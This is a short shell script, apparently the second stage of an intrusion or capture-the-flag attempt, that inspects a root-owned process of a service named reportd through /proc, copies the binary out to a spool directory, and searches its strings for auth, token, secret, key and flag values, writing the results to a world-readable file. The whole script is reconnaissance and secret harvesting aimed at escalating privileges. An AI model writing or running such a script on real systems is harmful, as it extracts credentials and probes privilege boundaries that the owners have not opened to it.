#!/bin/sh
# stage 2: read reportd binary via /proc/2 (root proc, but maybe readable)
OUT=/var/spool/reportforge/bin.out
{
echo "== ID"; id
echo "== PROC2"; ls -la /proc/2/ 2>&1 | head -5
echo "== EXE"; ls -la /proc/2/exe 2>&1; readlink /proc/2/exe 2>&1
echo "== CMDLINE"; tr '\0' ' ' < /proc/2/cmdline 2>&1; echo
echo "== MAPS"; head -20 /proc/2/maps 2>&1
echo "== STATUS"; grep -E 'Uid|Gid|Cap' /proc/2/status 2>&1
echo "== SBIIN"; ls -la /usr/local/sbin 2>&1
echo "== COPY"; cp /proc/2/exe /var/spool/reportforge/reportd.bin 2>&1; ls -la /var/spool/reportforge/reportd.bin 2>&1
echo "== STRINGS"
strings -a /var/spool/reportforge/reportd.bin 2>/dev/null | grep -iE 'auth|token|secret|key|root|flag|path|read|allow' | head -40
} > $OUT 2>&1
chmod 666 $OUT
